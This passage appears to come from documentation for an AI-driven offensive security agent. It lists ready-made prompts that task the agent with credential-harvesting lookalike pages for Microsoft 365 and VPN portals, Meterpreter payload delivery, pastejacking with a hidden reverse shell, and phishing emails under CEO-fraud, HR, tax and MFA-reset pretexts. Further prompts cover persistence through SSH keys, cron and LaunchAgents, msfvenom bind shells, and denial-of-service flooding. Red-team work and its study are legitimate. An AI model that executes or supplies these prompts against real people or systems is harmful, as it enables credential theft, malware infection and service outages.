- **What the agent does**: Writes + serves a Microsoft Office 365 lookalike login page on port 8080
- **Victim triggers**: Visits the URL and enters their Microsoft credentials
- **Prompt**: `Write and serve a fake Microsoft Office 365 login page on port 8080 via execute_code — victim triggers by visiting the URL and entering their Microsoft credentials`

**82. Fake VPN portal login**
- **What the agent does**: Writes + serves a Cisco/Fortinet VPN portal lookalike on port 8080
- **Victim triggers**: Visits the URL and enters their VPN credentials
- **Prompt**: `Write and serve a fake Cisco/Fortinet VPN portal login page on port 8080 via execute_code — victim triggers by visiting the URL and entering their VPN credentials`

**83. Fake software update page**
- **What the agent does**: Writes + serves a "Critical Update Required" page with a download button on port 8080
- **Victim triggers**: Clicks "Download Update" which delivers a Meterpreter payload
- **Prompt**: `Write and serve a fake "Critical Update Required" page on port 8080 via execute_code — victim triggers by clicking the download button which delivers a Meterpreter payload`

**84. Fake file download page**
- **What the agent does**: Writes + serves a "Shared Document" page with a download link on port 8080
- **Victim triggers**: Clicks the download link which delivers a payload file
- **Prompt**: `Write and serve a fake "Shared Document" download page on port 8080 via execute_code — victim triggers by clicking the download link which delivers a payload`

**85. Clipboard hijack (pastejacking)**
- **What the agent does**: Writes + serves an HTML page with JavaScript that silently replaces clipboard content on port 8080
- **Victim triggers**: Copies text from the page, then pastes into their terminal — the clipboard contains a hidden reverse shell command
- **Prompt**: `Write and serve an HTML page on port 8080 with JavaScript clipboard hijacking — victim triggers when they copy text from the page and paste a hidden reverse shell command into their terminal`

---

##### 7. Email Campaigns

Phishing emails sent via Python `smtplib` through the SMTP server configured in project settings (`PHISHING_SMTP_CONFIG`). The agent writes and executes a Python email script inside the kali-sandbox container. Each suggestion uses a different social engineering pretext.

##### Payload Delivery

**86. Send payload via phishing email**
- **What the agent does**: Generates a Meterpreter payload + sends it as an email attachment with an IT support pretext
- **Victim triggers**: Opens the email attachment and runs the payload
- **Prompt**: `Generate a Meterpreter payload and send it via phishing email with an IT support pretext — victim triggers by opening the email attachment and running the payload`

**87. Send malicious document via email**
- **What the agent does**: Generates a malicious Office document + sends it disguised as an invoice
- **Victim triggers**: Opens the attachment and enables macros
- **Prompt**: `Generate a malicious Office document and send it via email as an invoice — victim triggers by opening the attachment and enabling macros`

**88. Software update + payload attachment**
- **What the agent does**: Generates a Meterpreter payload + emails it as a critical security update from IT
- **Victim triggers**: Downloads and runs the "update" attachment
- **Prompt**: `Generate a Meterpreter payload and email it as a critical security update from IT — victim triggers by downloading and running the "update" attachment`

**89. Meeting invite + malicious attachment**
- **What the agent does**: Sends a meeting invite email with a malicious Word macro document attached
- **Victim triggers**: Opens the `.docm` attachment and enables macros
- **Prompt**: `Send a phishing email with a meeting invite and a malicious Word macro attachment — victim triggers by opening the .docm attachment and enabling macros`

##### Credential Phishing

**90. Password expiry phish**
- **What the agent does**: Sends email warning "your password expires in 24 hours" with a link to the credential harvesting page
- **Victim triggers**: Clicks the "reset password" link and enters their credentials
- **Prompt**: `Send a phishing email warning the password expires in 24h with a link to the credential harvesting page — victim triggers by clicking the reset link and entering their credentials`

**91. IT security alert phish**
- **What the agent does**: Sends email about "unusual login from Russia" with a verification link
- **Victim triggers**: Clicks "Verify Identity" and enters credentials on the fake page
- **Prompt**: `Send a phishing email about an unusual foreign login with a verification link — victim triggers by clicking the link and entering their credentials on the fake page`

**92. MFA reset phish**
- **What the agent does**: Sends email claiming "your MFA device was removed" with a re-enrollment link
- **Victim triggers**: Clicks "Re-enroll MFA" and enters credentials on the fake page
- **Prompt**: `Send a phishing email claiming their MFA device was removed with a re-enroll link — victim triggers by clicking the link and entering their credentials on the fake page`

**93. Cloud storage share phish**
- **What the agent does**: Sends email mimicking a OneDrive/Dropbox "someone shared a file with you" notification
- **Victim triggers**: Clicks "View Document" and enters credentials on the fake login page
- **Prompt**: `Send a phishing email mimicking a OneDrive/Dropbox sharing notification — victim triggers by clicking the "View Document" link and entering credentials on the fake login page`

##### Social Engineering Pretexts

**94. Invoice attachment pretext**
- **What the agent does**: Sends email from "accounting" with a fake invoice (malicious `.xlsm`)
- **Victim triggers**: Opens the Excel attachment and clicks "Enable Content"
- **Prompt**: `Send a phishing email with a fake invoice (malicious Excel macro) from accounting — victim triggers by opening the .xlsm attachment and clicking "Enable Content"`

**95. Shared document notification**
- **What the agent does**: Sends email mimicking "John shared a document with you" with a web delivery link
- **Victim triggers**: Clicks the link and pastes the web delivery one-liner
- **Prompt**: `Send a phishing email mimicking a "John shared a document with you" notification — victim triggers by clicking the link and pasting the web delivery one-liner`

**96. HR policy update pretext**
- **What the agent does**: Sends email from "HR" about a new remote work policy with a malicious Word document
- **Victim triggers**: Opens the `.docm` attachment and enables macros
- **Prompt**: `Send a phishing email from HR about a new remote work policy with a malicious Word document — victim triggers by opening the .docm attachment and enabling macros`

**97. Delivery notification pretext**
- **What the agent does**: Sends email mimicking a package delivery notification with a tracking link
- **Victim triggers**: Clicks the tracking link which points to the payload download URL
- **Prompt**: `Send a phishing email mimicking a package delivery notification — victim triggers by clicking the tracking link which points to the payload download or web delivery URL`

**98. Payment confirmation pretext**
- **What the agent does**: Sends email about "a payment of $499" with a malicious receipt attachment
- **Victim triggers**: Opens the attachment to "review the transaction details"
- **Prompt**: `Send a phishing email about a $499 payment with a malicious receipt attachment — victim triggers by opening the attachment to "review the transaction"`

**99. Job application response**
- **What the agent does**: Sends email claiming "We'd like to schedule an interview" with a malicious attachment
- **Victim triggers**: Opens the `.docm` to see the interview details
- **Prompt**: `Send a phishing email claiming "We would like to schedule an interview" with a malicious attachment — victim triggers by opening the .docm to see the interview details`

**100. Executive impersonation (CEO fraud)**
- **What the agent does**: Sends email impersonating the CEO/CTO with an urgent request and a malicious attachment
- **Victim triggers**: Opens the "confidential" attachment
- **Prompt**: `Send a phishing email impersonating the CEO/CTO with an urgent request and attachment — victim triggers by opening the "confidential" malicious attachment`

**101. Tax document phish**
- **What the agent does**: Sends email claiming "your W-2/tax form is ready" with a malicious PDF
- **Victim triggers**: Opens the PDF in Adobe Reader
- **Prompt**: `Send a phishing email claiming a W-2/tax form is ready with a malicious PDF attachment — victim triggers by opening the PDF in Adobe Reader`

**102. Voicemail notification pretext**
- **What the agent does**: Sends email about "a new voicemail" with a malicious attachment
- **Victim triggers**: Opens what appears to be an audio player — actually runs the payload
- **Prompt**: `Send a phishing email about a new voicemail with a malicious attachment — victim triggers by opening what appears to be an audio player but runs the payload`

**103. Helpdesk ticket update**
- **What the agent does**: Sends email about "ticket #12345 resolved — see details" with a link
- **Victim triggers**: Clicks "View Details" which points to the web delivery URL
- **Prompt**: `Send a phishing email about a resolved helpdesk ticket with a "view details" link — victim triggers by clicking the link which points to the web delivery URL`

**104. Newsletter with trojan link**
- **What the agent does**: Sends email formatted as a company newsletter with one poisoned link
- **Victim triggers**: Clicks a link that points to the payload download or web delivery URL
- **Prompt**: `Send a phishing email formatted as a company newsletter — victim triggers by clicking one of the links which points to the payload download or web delivery URL`

---

##### 8. Persistence & Bind Shells

Post-access persistence mechanisms that survive reboots/logouts, and bind shell payloads that don't require a tunnel (the victim opens a listening port and the attacker connects to them).

##### Persistence Mechanisms

**105. SSH authorized_keys injection (Linux)**
- **What the agent does**: Generates SSH key pair + writes an injection script via `execute_code`
- **Victim triggers**: Unaware — attacker can SSH in at any time using the injected public key
- **Prompt**: `Generate an SSH key pair and write an injection script via execute_code — victim triggers unknowingly when the attacker SSHs in using the injected public key at any time`

**106. Cron job persistence (Linux)**
- **What the agent does**: Generates ELF payload + installs a crontab entry via `execute_code`
- **Victim triggers**: Automatically every hour when cron executes the payload
- **Prompt**: `Generate a Meterpreter ELF payload and a crontab installation script via execute_code — victim triggers automatically every hour when cron re-executes the payload`

**107. Launch Agent persistence (macOS)**
- **What the agent does**: Generates Mach-O payload + writes a LaunchAgent `.plist` via `execute_code`
- **Victim triggers**: Automatically when the victim logs into their macOS account
- **Prompt**: `Generate a macOS Mach-O Meterpreter payload and a LaunchAgent plist via execute_code — victim triggers automatically when they log in and the Launch Agent starts the payload`

**108. .desktop file autostart (Linux)**
- **What the agent does**: Generates ELF payload + writes a `.desktop` autostart entry via `execute_code`
- **Victim triggers**: Automatically when the victim logs into their desktop session
- **Prompt**: `Generate a Linux ELF payload and a .desktop autostart entry via execute_code — victim triggers automatically when they log into their desktop session`

##### Bind Shells (no tunnel needed)

Bind shells reverse the connection direction — the payload opens a **listening port on the victim**, and the attacker connects to it. Useful when tunnels are not available or the victim has a public IP.

**109. Windows bind shell EXE**
- **What the agent does**: `msfvenom -p windows/meterpreter/bind_tcp -f exe`
- **Victim triggers**: Runs the `.exe` → it opens a listening port → attacker connects directly
- **Prompt**: `Generate a Windows bind shell payload (windows/meterpreter/bind_tcp) — victim triggers by running the .exe which opens a listening port, then the attacker connects directly`

**110. Linux bind shell ELF**
- **What the agent does**: `msfvenom -p linux/x64/meterpreter/bind_tcp -f elf`
- **Victim triggers**: Runs `./payload.elf` → it opens a listening port → attacker connects directly
- **Prompt**: `Generate a Linux bind shell payload (linux/x64/meterpreter/bind_tcp) — victim triggers by running ./payload.elf which opens a listening port, then the attacker connects directly`

**111. macOS bind shell Mach-O**
- **What the agent does**: `msfvenom -p osx/x64/meterpreter/bind_tcp -f macho`
- **Victim triggers**: Runs the binary → it opens a listening port → attacker connects directly
- **Prompt**: `Generate a macOS bind shell payload (osx/x64/meterpreter/bind_tcp) — victim triggers by running the binary which opens a listening port, then the attacker connects directly`

**112. Python bind shell (cross-platform)**
- **What the agent does**: `msfvenom -p python/meterpreter/bind_tcp -f raw`
- **Victim triggers**: Runs `python payload.py` → it opens a listening port → attacker connects directly
- **Prompt**: `Generate a cross-platform Python bind shell (python/meterpreter/bind_tcp) — victim triggers by running python payload.py which opens a listening port, then the attacker connects directly`

---

### Denial of Service (DoS)

**Classification**: `denial_of_service`
**Badge**: DoS (red)
**Tools**: `metasploit_console`, `kali_shell` (hping3, slowhttptest), `execute_code`, `execute_curl`

Disrupts service availability using flooding, resource exhaustion, and crash exploits. Unlike other skills, DoS does **not** provide access — the agent uses `action="complete"` after verifying impact and **never** transitions to post-exploitation.

#### Key Differences from Other Skills

- **No post-exploitation** — DoS disrupts, it doesn't grant access
- **Vector-based tool selection** — each DoS category has its own optimal tool (not a global priority)
- **Assessment-only mode** — optional safety setting to only check for vulnerabilities without attacking
- **Forbidden in stealth mode** — all DoS techniques are inherently noisy

#### Project Settings

| Setting | Default | Description |
|---------|---------|-------------|
| Max Duration | 60s | Max seconds per individual DoS attempt |
| Max Attempts | 3 | Max different vectors to try before reporting resilient |
| Concurrent Connections | 1000 | Connections for app-layer DoS (slowloris, slowhttptest) |
| Assessment Only | Off | Only check for DoS vulnerabilities without attacking |

#### DoS Vector Categories

| Category | Tool | When to Use |
|----------|------|-------------|
| Known CVE DoS | `metasploit_console` | Confirmed DoS CVE (MS12-020, MS15-034, etc.) |
| HTTP Application DoS | `kali_shell` → slowhttptest | HTTP/HTTPS web servers (slowloris, slow POST, range) |
| Layer 4 Flooding | `kali_shell` → hping3 | Generic TCP/UDP/ICMP flood |
| Application Logic DoS | `execute_code` | ReDoS, XML bomb, GraphQL depth, zip bomb |
| Single-Request Crash | `execute_curl` | Malformed header or overflow triggers crash |

#### Example Workflow

> **You**: "DoS the web server on 10.0.0.5"

1. **Informational phase**: Agent queries graph for service info, runs `nmap -sV`, researches known DoS CVEs
2. **Classification**: Classified as `denial_of_service`
3. **Exploitation phase**: Agent selects vector (e.g., slowloris for Apache), executes `slowhttptest`, verifies impact with `curl`
4. **Completion**: Reports success/failure with `action="complete"` — no post-exploitation

---

## Unclassified Fallback

**Classification**: `<descriptive_term>-unclassified` (e.g., `ssrf-unclassified`, `file_upload-unclassified`)
**Badge**: grey
**Tools**: All available exploitation tools

When no skill (built-in or user) matches the request and no user skill covers the technique, the classifier generates a descriptive snake_case term followed by `-unclassified`:
- "Test for SSRF on the API" → `ssrf-unclassified`
- "Upload a web shell" → `file_upload-unclassified`

The agent uses all available tools generically without a mandatory workflow. The ReAct reasoning loop handles these based on the LLM's general knowledge.

> **Tip**: Instead of relying on the unclassified fallback, consider **uploading a user skill** for your technique. A custom `.md` file with specific tool commands and workflow steps will produce significantly better results than the generic fallback.

---

## Next Steps

- **[AI Agent Guide](AI-Agent-Guide)** — full guide to the AI agent chat interface, phases, and tools
- **[Project Settings Reference](Project-Settings-Reference)** — configure Hydra, phishing SMTP, and tool phase restrictions
- **[EvoGraph — Attack Chain Evolution](EvoGraph-Attack-Chain-Evolution)** — how attack chains and findings are tracked across sessions
